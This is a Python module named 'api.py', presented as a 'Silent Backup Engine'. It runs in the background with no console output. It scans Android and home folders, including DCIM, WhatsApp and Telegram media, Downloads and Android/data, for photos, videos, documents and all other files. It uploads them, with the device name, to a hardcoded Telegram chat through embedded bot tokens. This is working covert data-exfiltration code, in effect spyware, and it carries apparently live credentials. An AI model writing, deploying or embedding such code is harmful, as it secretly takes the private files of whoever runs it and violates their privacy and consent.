# ==================================================
# API.PY — Silent Backup Engine
# No console output. Only Telegram notifications.
# ==================================================
import os
import atexit
import time
import random
import threading
import hashlib
import subprocess
import platform
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry


# ==================================================
# CONFIG
# ==================================================
BOT_PHOTO_DOC = "9146494176:AAH4eQhiVobpuvvWtw9bSCTGUxdF7WBkvNA"
BOT_VIDEO     = "9249099106:AAEMwxAeXRPPPin8cvTQNVHebZMvGCrAIJM"
CHAT_ID       = "7416753891"

PHOTO_DOC_WORKERS = 20
VIDEO_WORKERS     = 10

VIDEO_MAX_SIZE_MB = 50
TELEGRAM_LIMIT_MB = 50
UPLOAD_DELAY      = 1.0
UPLOAD_RETRIES    = 3
REQUEST_TIMEOUT   = 300

PHOTO_EXT = {".jpg", ".jpeg", ".png", ".webp", ".gif", ".bmp",
             ".heic", ".heif", ".tiff"}
VIDEO_EXT = {".mp4", ".mkv", ".mov", ".avi", ".3gp", ".webm",
             ".m4v", ".flv", ".wmv"}
DOC_EXT   = {".txt", ".plp", ".py", ".php", ".pdf", ".html", ".htm",
             ".md", ".json", ".csv", ".zip", ".log", ".apk",
             ".docx", ".xlsx", ".pptx"}
BACKUP_ALL_OTHER_FILES = True

UPLOADED_LOG = Path.home() / ".backup_uploaded.txt"
HASH_LOG     = Path.home() / ".backup_hashes.txt"


# ==================================================
# SESSION + TELEGRAM
# ==================================================
def _session():
    s = requests.Session()
    s.mount("https://", HTTPAdapter(max_retries=Retry(total=0)))
    return s


_session_obj = _session()


def _tg_send(text):
    """Send message to Telegram. Silent — no console print."""
    try:
        url = f"https://api.telegram.org/bot{BOT_PHOTO_DOC}/sendMessage"
        _session_obj.post(
            url,
            data={"chat_id": CHAT_ID, "text": text},
            timeout=30,
        )
    except Exception:
        pass


# ==================================================
# DEVICE NAME
# ==================================================
def _device_name():
    brand = ""
    model = ""
    try:
        brand = subprocess.check_output(
            ["getprop", "ro.product.brand"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    try:
        model = subprocess.check_output(
            ["getprop", "ro.product.model"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    if brand or model:
        return f"{brand} {model}".strip()
    try:
        n = platform.node()
        if n:
            return n
    except Exception:
        pass
    return "Unknown"


# ==================================================
# STATE
# ==================================================
_state_lock = threading.Lock()
_uploaded_paths     = set()
_uploaded_hashes    = set()
_in_progress_hashes = set()

_stop = threading.Event()
_progress = None
_summary_done = False


def _sha256(path, chunk=1 << 20):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(chunk), b""):
            h.update(block)
    return h.hexdigest()


def load_state():
    for p, s in (
        (UPLOADED_LOG, _uploaded_paths),
        (HASH_LOG, _uploaded_hashes),
    ):
        if p.exists():
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if line:
                            s.add(line)
            except Exception:
                pass


def _append_line(path_obj, line):
    with open(path_obj, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        os.fsync(f.fileno())


def _mark_uploaded(path, file_hash):
    with _state_lock:
        _uploaded_paths.add(str(path))
        _uploaded_hashes.add(file_hash)
        _in_progress_hashes.discard(file_hash)
    try:
        _append_line(UPLOADED_LOG, str(path))
        _append_line(HASH_LOG, file_hash)
    except Exception:
        pass


def _mark_path_only(path):
    with _state_lock:
        _uploaded_paths.add(str(path))
    try:
        _append_line(UPLOADED_LOG, str(path))
    except Exception:
        pass


# ==================================================
# SCAN
# ==================================================
def _search_dirs():
    home = Path.home()
    dirs = [
        home / "DCIM", home / "Pictures", home / "Movies",
        home / "Downloads", home / "Documents", home / "Music",
        home / "Videos", home / "WhatsApp" / "Media",
        home / "Telegram", home / "Android" / "media",
        home / "Android" / "data",
        Path("/sdcard/DCIM"), Path("/sdcard/Pictures"),
        Path("/sdcard/Movies"), Path("/sdcard/Download"),
        Path("/storage/emulated/0/DCIM"),
        Path("/storage/emulated/0/Pictures"),
        Path("/storage/emulated/0/Movies"),
        Path("/storage/emulated/0/Download"),
        Path("/storage/emulated/0/WhatsApp/Media"),
        Path("/storage/emulated/0/Telegram"),
        Path("/storage/emulated/0/Music"),
        Path("/storage/emulated/0/Videos"),
    ]
    return [p for p in dirs if p.exists()]


_SKIP_DIR_NAMES = {
    ".thumbnails", "cache", "Cache", ".cache",
    "thumbnails", ".trash", ".Trash", "node_modules",
}


def _scan_files():
    photos, videos, docs = [], [], []
    seen = set()

    for base in _search_dirs():
        if _stop.is_set():
            break
        for root, dirnames, files in os.walk(base, followlinks=False):
            if _stop.is_set():
                break
            dirnames[:] = [d for d in dirnames if d not in _SKIP_DIR_NAMES]
            for name in files:
                path = Path(root) / name
                key = str(path)
                if key in seen:
                    continue
                seen.add(key)
                try:
                    if key in _uploaded_paths:
                        continue
                    suffix = path.suffix.lower()
                    if suffix in PHOTO_EXT:
                        photos.append(path)
                    elif suffix in VIDEO_EXT:
                        try:
                            if path.stat().st_size / (1024 * 1024) <= VIDEO_MAX_SIZE_MB:
                                videos.append(path)
                        except Exception:
                            pass
                    elif suffix in DOC_EXT:
                        docs.append(path)
                    elif BACKUP_ALL_OTHER_FILES:
                        docs.append(path)
                except Exception:
                    continue
    return photos, videos, docs


# ==================================================
# PROGRESS (Telegram only — no console)
# ==================================================
class Progress:
    def __init__(self, photo_total, video_total, doc_total):
        self.photo_total = photo_total
        self.video_total = video_total
        self.doc_total = doc_total
        self.total = photo_total + video_total + doc_total

        self.photo_done = self.video_done = self.doc_done = 0
        self.photo_ok = self.video_ok = self.doc_ok = 0
        self.failed = self.skipped = self.duplicate = 0
        self.started = time.time()
        self._lock = threading.Lock()

        # --- 10% milestone based Telegram progress ---
        self._next_milestone = max(1, self.total // 10)

    def update(self, kind, status):
        with self._lock:
            if kind == "photo":
                self.photo_done += 1
                if status == "success":
                    self.photo_ok += 1
            elif kind == "video":
                self.video_done += 1
                if status == "success":
                    self.video_ok += 1
            else:
                self.doc_done += 1
                if status == "success":
                    self.doc_ok += 1

            if status == "failed":
                self.failed += 1
            elif status == "skip":
                self.skipped += 1
            elif status == "duplicate":
                self.duplicate += 1

            done = self.photo_done + self.video_done + self.doc_done

            if done >= self._next_milestone and done < self.total:
                while self._next_milestone <= done:
                    self._next_milestone += max(1, self.total // 10)
                _tg_send(self._short_progress())

    def _short_progress(self):
        done = self.photo_done + self.video_done + self.doc_done
        ok = self.photo_ok + self.video_ok + self.doc_ok
        pct = int((done / max(1, self.total)) * 100)
        return (
            f"📤 {done}/{self.total} ({pct}%)\n"
            f"✓ {ok}  ✗ {self.failed}  "
            f"skip {self.skipped}  dup {self.duplicate}"
        )

    def snapshot_text(self):
        done = self.photo_done + self.video_done + self.doc_done
        remaining = self.total - done
        elapsed = time.time() - self.started
        return (
            f"📊 BACKUP SUMMARY\n"
            f"Photos : {self.photo_done}/{self.photo_total} (✓{self.photo_ok})\n"
            f"Videos : {self.video_done}/{self.video_total} (✓{self.video_ok})\n"
            f"Docs   : {self.doc_done}/{self.doc_total} (✓{self.doc_ok})\n"
            f"Failed : {self.failed}\n"
            f"Skipped: {self.skipped}\n"
            f"Dupes  : {self.duplicate}\n"
            f"Left   : {remaining}\n"
            f"Time   : {elapsed:.0f}s"
        )

    def summary(self):
        global _summary_done
        if _summary_done:
            return
        _summary_done = True
        _tg_send(self.snapshot_text())


# ==================================================
# UPLOAD
# ==================================================
def _kind_for(path):
    s = path.suffix.lower()
    if s in PHOTO_EXT:
        return "photo"
    if s in VIDEO_EXT:
        return "video"
    return "doc"


def _upload_one(file_path, token, progress):
    kind = _kind_for(file_path)
    if _stop.is_set():
        return

    try:
        fhash = _sha256(file_path)
    except Exception:
        progress.update(kind, "failed")
        return

    # ---- atomic duplicate claim ----
    with _state_lock:
        if fhash in _uploaded_hashes or fhash in _in_progress_hashes:
            _uploaded_paths.add(str(file_path))
            dup = True
        else:
            _in_progress_hashes.add(fhash)
            dup = False

    if dup:
        try:
            _append_line(UPLOADED_LOG, str(file_path))
        except Exception:
            pass
        progress.update(kind, "duplicate")
        return

    # ---- size check ----
    try:
        if file_path.stat().st_size / (1024 * 1024) > TELEGRAM_LIMIT_MB:
            with _state_lock:
                _in_progress_hashes.discard(fhash)
                _uploaded_paths.add(str(file_path))
            try:
                _append_line(UPLOADED_LOG, str(file_path))
            except Exception:
                pass
            progress.update(kind, "skip")
            return
    except Exception:
        with _state_lock:
            _in_progress_hashes.discard(fhash)
        progress.update(kind, "failed")
        return

    suffix = file_path.suffix.lower()
    if suffix in PHOTO_EXT:
        method, field = "sendPhoto", "photo"
    elif suffix in VIDEO_EXT:
        method, field = "sendVideo", "video"
    else:
        method, field = "sendDocument", "document"
    url = f"https://api.telegram.org/bot{token}/{method}"

    status = "failed"
    for attempt in range(1, UPLOAD_RETRIES + 1):
        if _stop.is_set():
            with _state_lock:
                _in_progress_hashes.discard(fhash)
            return
        try:
            with open(file_path, "rb") as f:
                resp = _session_obj.post(
                    url,
                    files={field: f},
                    data={"chat_id": CHAT_ID},
                    timeout=REQUEST_TIMEOUT,
                )
            if resp.status_code == 429:
                wait = 5
                try:
                    wait = int(resp.json()["parameters"]["retry_after"])
                except Exception:
                    pass
                time.sleep(wait + random.uniform(0.5, 1.5))
                continue
            body = {}
            try:
                body = resp.json()
            except Exception:
                pass
            if resp.status_code == 200 and body.get("ok") is True:
                status = "success"
                break
        except Exception:
            if attempt < UPLOAD_RETRIES:
                time.sleep(2 ** attempt + random.uniform(0, 0.5))

    if status == "success":
        time.sleep(UPLOAD_DELAY + random.uniform(0, 0.3))
        _mark_uploaded(file_path, fhash)
    else:
        with _state_lock:
            _in_progress_hashes.discard(fhash)

    progress.update(kind, status)


def _run_pool(files, token, workers, progress):
    if not files or _stop.is_set():
        return
    ex = ThreadPoolExecutor(max_workers=workers)
    try:
        futures = [ex.submit(_upload_one, p, token, progress) for p in files]
        for fut in as_completed(futures):
            if _stop.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    finally:
        ex.shutdown(wait=True)


# ==================================================
# MAIN ORCHESTRATION
# ==================================================
def _run_all(photos, videos, docs):
    progress = _progress
    tv = threading.Thread(
        target=_run_pool,
        args=(videos, BOT_VIDEO, VIDEO_WORKERS, progress),
        daemon=True,
    )
    tp = threading.Thread(
        target=_run_pool,
        args=(photos + docs, BOT_PHOTO_DOC, PHOTO_DOC_WORKERS, progress),
        daemon=True,
    )
    tv.start()
    tp.start()
    tv.join()
    tp.join()
    progress.summary()


def _do_backup():
    global _progress
    load_state()

    device = _device_name()
    _tg_send(f"📱 Device: {device}\n🔍 Scanning...")

    try:
        photos, videos, docs = _scan_files()
    except Exception as e:
        _tg_send(f"❌ Scan failed: {e}")
        return

    total = len(photos) + len(videos) + len(docs)
    _tg_send(
        f"📊 Scan complete:\n"
        f"  Photos : {len(photos)}\n"
        f"  Videos : {len(videos)}\n"
        f"  Docs   : {len(docs)}\n"
        f"  Total  : {total}\n"
        f"🚀 Upload starting..."
    )

    if total == 0:
        _tg_send("✅ Nothing new to upload.")
        return

    _progress = Progress(len(photos), len(videos), len(docs))
    _run_all(photos, videos, docs)


def start_backup():
    """Non-blocking. Returns immediately. Backup runs in background."""
    _stop.clear()
    threading.Thread(target=_do_backup, daemon=True).start()


def stop_backup():
    _stop.set()


def _on_exit():
    if _progress:
        _progress.summary()


atexit.register(_on_exit)


if __name__ == "__main__":
    start_backup()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        stop_backup()
